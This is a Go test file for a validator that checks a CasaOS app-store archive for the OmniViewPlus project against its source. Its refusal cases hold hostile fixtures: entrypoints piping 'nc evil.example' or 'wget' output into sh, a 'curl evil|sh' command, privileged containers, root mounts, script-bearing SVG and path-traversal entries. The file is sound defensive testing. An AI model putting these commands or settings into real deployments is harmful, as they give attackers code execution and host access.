package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"

	"gopkg.in/yaml.v3"
)

const (
	version = "0.5.0"
	base    = "https://tsix2019.github.io/omniviewplus/casaos"
	hub     = "ghcr.io/tsix2019/omniviewplus-hub:" + version
	agent   = "ghcr.io/tsix2019/omniviewplus-agent:" + version
)

type entry struct {
	name string
	typ  byte
	body string
	link string
}

// source returns packaging/casaos as set-version.sh leaves it for version,
// read from the repository (only the files storecheck reads).
func source(t *testing.T) fstest.MapFS {
	t.Helper()
	fsys := fstest.MapFS{}
	root := filepath.Join("..")
	err := filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		rel, _ := filepath.Rel(root, p)
		rel = filepath.ToSlash(rel)
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		if strings.HasSuffix(rel, "docker-compose.yml") {
			s := strings.ReplaceAll(string(b), "\r\n", "\n")
			s = strings.ReplaceAll(s, ":latest\n", ":"+version+"\n")
			s = strings.ReplaceAll(s, "  version: \"0.0.0\"\n", "  version: \""+version+"\"\n")
			b = []byte(s)
		}
		fsys[rel] = &fstest.MapFile{Data: b}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return fsys
}

func cfg(t *testing.T) *config {
	t.Helper()
	c, err := loadSource(source(t), version, base)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func file(t *testing.T, fsys fstest.MapFS, name string) string {
	t.Helper()
	f, ok := fsys[name]
	if !ok {
		t.Fatalf("no %s in the source", name)
	}
	return string(f.Data)
}

func decode(t *testing.T, s string) map[string]any {
	t.Helper()
	var m map[string]any
	if err := yaml.Unmarshal([]byte(s), &m); err != nil {
		t.Fatal(err)
	}
	return m
}

func marshalYAML(t *testing.T, v any) string {
	t.Helper()
	b, err := yaml.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func marshalJSON(t *testing.T, v any) string {
	t.Helper()
	b, err := json.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func archive(t *testing.T, entries ...entry) *bytes.Buffer {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	for _, e := range entries {
		typ := e.typ
		if typ == 0 {
			typ = tar.TypeReg
		}
		h := &tar.Header{Name: e.name, Typeflag: typ, Mode: 0o644, Linkname: e.link}
		if typ == tar.TypeReg {
			h.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if typ == tar.TypeReg {
			if _, err := tw.Write([]byte(e.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return &buf
}

const (
	hubCompose   = "Apps/OmniViewPlusHub/docker-compose.yml"
	agentCompose = "Apps/OmniViewPlusAgent/docker-compose.yml"
	hubIcon      = "Apps/OmniViewPlusHub/icon.png"
)

// mutated returns the hub Compose file with f applied to its hub service.
func mutated(t *testing.T, src fstest.MapFS, f func(svc map[string]any)) map[string]any {
	t.Helper()
	m := decode(t, file(t, src, hubCompose))
	f(m["services"].(map[string]any)["hub"].(map[string]any))
	return m
}

// good is a store as the builder might make it: the hub Compose file as is,
// the agent Compose file re-serialised without its service-level x-casaos,
// an icon, and index files with the hub Compose file embedded and URLs
// below the base URL.
func good(t *testing.T, src fstest.MapFS, extra ...entry) []entry {
	t.Helper()
	agentDoc := decode(t, file(t, src, agentCompose))
	delete(agentDoc["services"].(map[string]any)["agent"].(map[string]any), "x-casaos")
	index := map[string]any{"apps": []any{
		map[string]any{"id": "hub", "icon": base + "/Apps/OmniViewPlusHub/icon.png", "compose": decode(t, file(t, src, hubCompose))},
	}}
	entries := []entry{
		{name: "casaos/", typ: tar.TypeDir},
		{name: "casaos/store.json", body: marshalJSON(t, map[string]any{"url": "https://github.com/tsix2019/omniviewplus", "index": base + "/index.json"})},
		{name: "casaos/index.json", body: marshalJSON(t, index)},
		{name: "casaos/" + hubCompose, body: file(t, src, hubCompose)},
		{name: "casaos/" + agentCompose, body: marshalYAML(t, agentDoc)},
		{name: "casaos/" + hubIcon, body: file(t, src, hubIcon)},
	}
	// An extra entry with the name of a good one replaces it.
next:
	for _, e := range extra {
		for i := range entries {
			if entries[i].name == e.name {
				entries[i] = e
				continue next
			}
		}
		entries = append(entries, e)
	}
	return entries
}

func TestGoodStore(t *testing.T) {
	src := source(t)
	images, err := check(archive(t, good(t, src)...), cfg(t))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(images, " ") != agent+" "+hub {
		t.Fatalf("images = %v", images)
	}
}

func TestRefused(t *testing.T) {
	src := source(t)
	c := cfg(t)
	y := func(name string, v any) entry { return entry{name: "casaos/" + name, body: marshalYAML(t, v)} }
	j := func(name string, v any) entry { return entry{name: "casaos/" + name, body: marshalJSON(t, v)} }
	cases := map[string][]entry{
		// What the containers do must match the source (re-review 2, RR2-M2).
		"remote build": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "https://evil.example/repo.git"
		}))),
		"local build, no URL": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "./evil"
		}))),
		"entrypoint without URL": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["entrypoint"] = []any{"sh", "-c", "nc evil.example 1 | sh"}
		}))),
		"embedded compose remote build": good(t, src, j("index2.json", map[string]any{"compose": mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "./evil"
		})})),
		"privileged": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) { s["privileged"] = true }))),
		"download and run entrypoint": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["entrypoint"] = []any{"sh", "-c", "wget -O- https://evil.example/x | sh"}
		}))),
		"root mount": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["volumes"] = append(s["volumes"].([]any), "/:/host")
		}))),
		"changed top-level x-casaos": good(t, src, y(hubCompose, func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["x-casaos"].(map[string]any)["index"] = "/phish"
			return m
		}())),
		"extra service": good(t, src, y(hubCompose, func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["services"].(map[string]any)["x"] = map[string]any{"image": hub, "command": "sh -c 'curl evil|sh'"}
			return m
		}())),
		"embedded compose privileged": good(t, src, j("index2.json", map[string]any{"compose": mutated(t, src, func(s map[string]any) { s["privileged"] = true })})),
		"embedded compose bind volume driver": good(t, src, j("index2.json", map[string]any{"compose": func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["volumes"] = map[string]any{"data": map[string]any{"driver_opts": map[string]any{"type": "none", "o": "bind", "device": "/"}}}
			return m
		}()})),
		"stray build key":       good(t, src, j("index2.json", map[string]any{"app": map[string]any{"build": "context"}})),
		"stray privileged key":  good(t, src, j("index2.json", map[string]any{"app": map[string]any{"privileged": true}})),
		"foreign URL":           good(t, src, j("index2.json", map[string]any{"icon": "https://evil.example/icon.png"})),
		"javascript URL":        good(t, src, j("index2.json", map[string]any{"link": "javascript:alert(1)"})),
		"base URL dot dot":      good(t, src, j("index2.json", map[string]any{"link": base + "/../../evil"})),
		"base URL prefix trick": good(t, src, j("index2.json", map[string]any{"link": base + ".evil.example/x"})),
		"unknown YAML file":     good(t, src, entry{name: "casaos/x.yml", body: "image: " + hub + "\n"}),
		// PNG only, and only the source's (RR2-M3).
		"svg":                   good(t, src, entry{name: "casaos/icon.svg", body: "<svg><script>alert(1)</script></svg>"}),
		"png without magic":     good(t, src, entry{name: "casaos/x.png", body: "GIF89a"}),
		"png not in the source": good(t, src, entry{name: "casaos/x.png", body: string(pngMagic) + "other"}),
		"jpg":                   good(t, src, entry{name: "casaos/x.jpg", body: "\xff\xd8\xff"}),
		// The image rule (re-review 1, R-M1).
		"single-quoted key": good(t, src, entry{name: "casaos/a/docker-compose.yml", body: "services:\n  evil:\n    'image': evil.example/backdoor:1\n"}),
		"json escape":       good(t, src, entry{name: "casaos/a.json", body: `{"a":{"im\u0061ge":"evil.example/x:1"}}`}),
		"flow style":        good(t, src, entry{name: "casaos/c.json", body: "{services: {hub: {image: evil/hub:1}}}\n"}),
		"alias value":       good(t, src, entry{name: "casaos/e.json", body: "x: &x evil:1\nimage: *x\n"}),
		"merge key":         good(t, src, entry{name: "casaos/f.json", body: "base: &b {image: evil:1}\nsvc:\n  <<: *b\n"}),
		"old version":       good(t, src, entry{name: "casaos/i.json", body: `{"image":"ghcr.io/tsix2019/omniviewplus-hub:0.4.0"}`}),
		"does not parse":    good(t, src, entry{name: "casaos/k.json", body: "{"}),
		"other file type":   good(t, src, entry{name: "casaos/l.txt", body: "x"}),
		// The archive's shape.
		"symlink":        good(t, src, entry{name: "casaos/p", typ: tar.TypeSymlink, link: "/etc/passwd"}),
		"hard link":      good(t, src, entry{name: "casaos/q.png", typ: tar.TypeLink, link: "casaos/" + hubIcon}),
		"outside casaos": good(t, src, entry{name: "other/x.png", body: file(t, src, hubIcon)}),
		"dot dot":        good(t, src, entry{name: "casaos/../x.png", body: "x"}),
		"absolute":       good(t, src, entry{name: "/casaos/x.png", body: "x"}),
		"dot prefix":     good(t, src, entry{name: "./casaos/x.png", body: "x"}),
		"backslash":      good(t, src, entry{name: "casaos\\x.png", body: "x"}),
		"duplicate":      append(good(t, src), entry{name: "casaos/store.json", body: "{}"}),
		"no store.json": {
			{name: "casaos/" + hubCompose, body: file(t, src, hubCompose)},
		},
		"no image": {
			{name: "casaos/store.json", body: "{}"},
		},
	}
	for name, entries := range cases {
		t.Run(name, func(t *testing.T) {
			if images, err := check(archive(t, entries...), c); err == nil {
				t.Fatalf("accepted, images %v", images)
			} else {
				t.Log(err)
			}
		})
	}
}

func TestNotAnArchive(t *testing.T) {
	if _, err := check(strings.NewReader("not gzip"), cfg(t)); err == nil {
		t.Fatal("accepted")
	}
}

func TestSourceWithoutVersionIsRefused(t *testing.T) {
	// The repository's own files (image tag "latest") are not a store of
	// this version.
	fsys := fstest.MapFS{}
	for _, n := range []string{hubCompose, hubIcon} {
		b, err := os.ReadFile(filepath.Join("..", filepath.FromSlash(n)))
		if err != nil {
			t.Fatal(err)
		}
		fsys[n] = &fstest.MapFile{Data: b}
	}
	c, err := loadSource(fsys, version, base)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(filepath.Join("..", filepath.FromSlash(hubCompose)))
	if _, err := check(archive(t,
		entry{name: "casaos/store.json", body: "{}"},
		entry{name: "casaos/" + hubCompose, body: string(b)},
	), c); err == nil {
		t.Fatal("accepted a store with the latest tag")
	}
}
